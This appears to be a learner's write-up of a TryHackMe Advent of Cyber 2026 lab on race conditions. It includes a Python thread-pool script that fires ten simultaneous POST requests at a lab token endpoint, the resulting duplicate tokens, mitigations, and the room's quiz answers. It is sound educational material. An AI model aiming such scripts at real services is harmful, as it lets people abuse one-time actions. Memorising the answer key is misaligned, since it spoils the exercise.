---
title: "Day 12: Race Conditions in Web Applications"
description: "Test concurrent HTTP requests, explain shared-state timing bugs and review atomic operations, locks, transactions and idempotency controls."
permalink: /day-12/
tags:
  - "TryHackMe"
  - "Advent of Cyber 2026"
  - "Race Conditions"
  - "Web Security"
  - "Concurrency"
---

# Day 12: Race Conditions in Web Applications

## Learning focus

This walkthrough explains how simultaneous HTTP requests can observe the same backend state before it is updated. The result is interpreted as a concurrency defect, not merely as repeated execution.

> **Platform:** TryHackMe  
> **Event:** Advent of Cyber 2026  
> **Day:** 12  
> **Room:** Last Cookie Standing  
> **Status:** Completed — 100%  
> **Topics:** Race Conditions, Concurrent Requests, HTTP POST, Backend State Validation, Atomic Operations, Database Transactions

---

## 1. Introduction

Day 12 focuses on a **race condition** in the Wareville Incident Review Portal. The application should issue only one investigation token for a report, but concurrent requests can reach the backend before its state is updated. This timing gap can allow several tokens to be generated for the same report.

The challenge demonstrates why a backend must enforce security and business rules safely under concurrency. The AI-assisted reviewer recommends whether a token should be issued, but it is not the root cause of the vulnerability.

## 2. Learning Objectives

- Understand race conditions in web applications.
- Identify how concurrent requests can interfere with shared application state.
- Find the HTTP endpoint responsible for issuing an investigation token.
- Use Python threads to send simultaneous HTTP requests in an authorised lab.
- Inspect the results and identify duplicate token generation.
- Understand mitigations such as atomic operations, database locking, transactions, uniqueness constraints and idempotency.

---

## 3. Task 1 — Introduction

The scenario introduces the GET Bandits and a suspicious report in Wareville's Incident Review Portal.

The report is classified as high risk, and the AI-assisted reviewer recommends issuing an investigation token. The backend is responsible for deciding whether the token can actually be created.

**Status:** Completed.

---

## 4. Task 2 — Race Conditions

### 4.1 What Is a Race Condition?

A race condition happens when multiple requests or processes interact with the same resource and the final result depends on the timing or order in which operations execute.

The room uses the example of two elves trying to claim the same final cookie. Both requests check availability before the first claim has been recorded. Both checks may therefore succeed, allowing the same resource to be claimed twice.

In the portal, the backend follows this sequence:

1. Check whether the report already has an investigation token.
2. Generate an investigation token.
3. Mark the report as processed.

If several requests pass the initial check before the state update is committed, more than one request can generate a token.

### 4.2 Explore the Portal

The Wareville Incident Review Portal was available at the lab target:

`http://10.144.147.145/`

The report showed:

- Risk level: High
- Recommendation: Issue investigation token
- Reason: Multiple failed login attempts from an unknown IP were detected during the Christmas outage.

Issuing a token once changed the report from **Token issued: No** to **Token issued: Yes**. A second sequential attempt was rejected because a token had already been issued.

The lab was reset before the concurrency test so that the report returned to its initial state.

### 4.3 Identify the Sensitive Request

The token-generation action uses this HTTP request:

```http
POST /api/reports/12/issue-token
```

- `POST` is used because the request performs an action that changes application state.
- `/api/reports/12/issue-token` is the token-generation endpoint.
- `12` is the report identifier.

### 4.4 Send Concurrent Requests

The following Python script uses `concurrent.futures.ThreadPoolExecutor` and the `requests` library to send ten requests concurrently.

```python
import concurrent.futures
import requests

URL = "http://10.144.147.145/api/reports/12/issue-token"

def issue_token(_):
    response = requests.post(URL, timeout=10)
    try:
        return response.status_code, response.json()
    except ValueError:
        return response.status_code, response.text

with concurrent.futures.ThreadPoolExecutor(max_workers=10) as executor:
    results = list(executor.map(issue_token, range(10)))

for result in results:
    print(result)
```

Run the code in the AttackBox terminal using a Python heredoc:

```bash
python3 - <<'PY'
### Paste the Python script here
PY
```

The Python code must be executed by `python3`, not pasted directly into the Bash prompt.

### 4.5 Observe the Race Condition

The first attempt returned HTTP 409 for all ten requests because the report already had a token:

```text
409 Conflict
{"message": "Token already issued for this report.", "status": "error"}
```

After resetting the lab and running the concurrent script immediately, all ten requests succeeded:

```text
(200, {'ai_risk': 'High', 'message': 'Investigation token issued.',
       'status': 'success', 'token': 'INV-12-ADZHQT'})
...
(200, {'ai_risk': 'High', 'message': 'Investigation token issued.',
       'status': 'success', 'token': 'INV-12-IYW3U7'})
```

**Observed result: 10 out of 10 concurrent requests returned HTTP 200 and generated different investigation tokens.**

This confirmed that multiple requests passed the backend's initial validation before the report state was updated.

The lab's Token History showed the duplicate token generation, and the challenge flag was accepted by TryHackMe. The exact flag string was not retained in my captured notes.

### 4.6 Expected vs Actual Behaviour

| Expected behaviour | Actual vulnerable behaviour |
|---|---|
| One report should have one valid investigation token. | Ten concurrent requests generated ten distinct tokens. |
| The first request should mark the report as processed. | Multiple requests passed the initial check before the state update. |
| Later requests should be rejected. | All ten concurrent requests returned HTTP 200 in the successful test. |

---

## 5. How to Prevent Race Conditions

The room highlights several mitigations.

### Atomic Operations

Perform validation and state changes as one indivisible operation. Other requests must not be able to enter between the check and the update.

### Database Locking

Use suitable database locks to coordinate concurrent access to the same report and prevent multiple requests from processing it simultaneously.

### Transactions and Uniqueness Constraints

Use database transactions to keep state changes consistent. A database uniqueness constraint can enforce the one-token-per-report rule even when application requests overlap.

### Idempotency Controls

Design repeated requests for the same logical operation so they do not create additional tokens. An idempotency key or equivalent server-side operation record can help ensure retries do not duplicate side effects.

**Core security rule:** The backend must guarantee that only one investigation token can be issued per report, including when multiple requests arrive at nearly the same time.

---

## 6. Complete Answer Summary

| Question | Answer |
|---|---|
| What type of vulnerability can happen when multiple requests interact with the same resource at nearly the same time? | Race Condition |
| What makes a race condition possible when several requests reach the same resource before the backend updates its state? | Timing window |
| How many investigation tokens should one report generate? | one |
| What HTTP method is used to issue the token? | POST |
| Is the AI classifier the root cause of this vulnerability (yea/nay)? | nay |
| What flag is revealed after you generate multiple investigation tokens for the same report? | Accepted by TryHackMe; exact flag string not retained in my notes. |

**Room Status:** Completed — 100%.

---

## 7. Key Takeaways

- Race conditions occur when the timing of concurrent operations affects shared state.
- A check-then-update sequence can be vulnerable when it is not atomic.
- Sequential testing may not expose a race condition; concurrent requests can reveal it.
- Python's `concurrent.futures` can be used to perform controlled concurrent testing.
- HTTP 200 responses and distinct token values confirmed duplicate token creation in this lab.
- An application should enforce the one-token-per-report rule on the backend.
- Atomic operations, database locks, transactions, uniqueness constraints and idempotency controls help prevent duplicate side effects.
- The AI classifier was not the root cause; the vulnerability was in backend token-generation logic.

## References

- [PortSwigger — Race condition vulnerabilities](https://portswigger.net/web-security/race-conditions)

---

## 8. Advent of Cyber 2026 Progress

- [x] Day 01 — Who's Home?
- [x] Day 02 — Key Under the Mat
- [x] Day 03 — Gone Phishing
- [x] Day 04 — /home Alone
- [x] Day 05 — Open House
- [x] Day 06 — hLLM Alone
- [x] Day 07 — Home (Page) Alone
- [x] Day 08 — Behind Every Door
- [x] Day 09 — Next Door Neighbour
- [x] Day 10 — Let Myself In
- [x] Day 11 — Say the Magic Words
- [x] Day 12 — Last Cookie Standing
- [ ] Day 13–24 — Upcoming

**Overall Progress: 12/24 challenges completed (50%).**

---

**My takeaway:** A request that is safe when processed sequentially can become vulnerable when multiple requests arrive at the same time. Applications must enforce critical state changes atomically and at the backend.

*Personal learning notes from TryHackMe Advent of Cyber 2026 — Last Cookie Standing.*

#TryHackMe #AdventOfCyber2026 #RaceCondition #WebSecurity #CyberSecurity #InfoSec #Python #EthicalHacking

---

## Related write-ups

[Day 11 write-up](../day-11/index.md) · [Advent of Cyber homepage](../index.md) · [Day 13 write-up](../day-13/index.md)
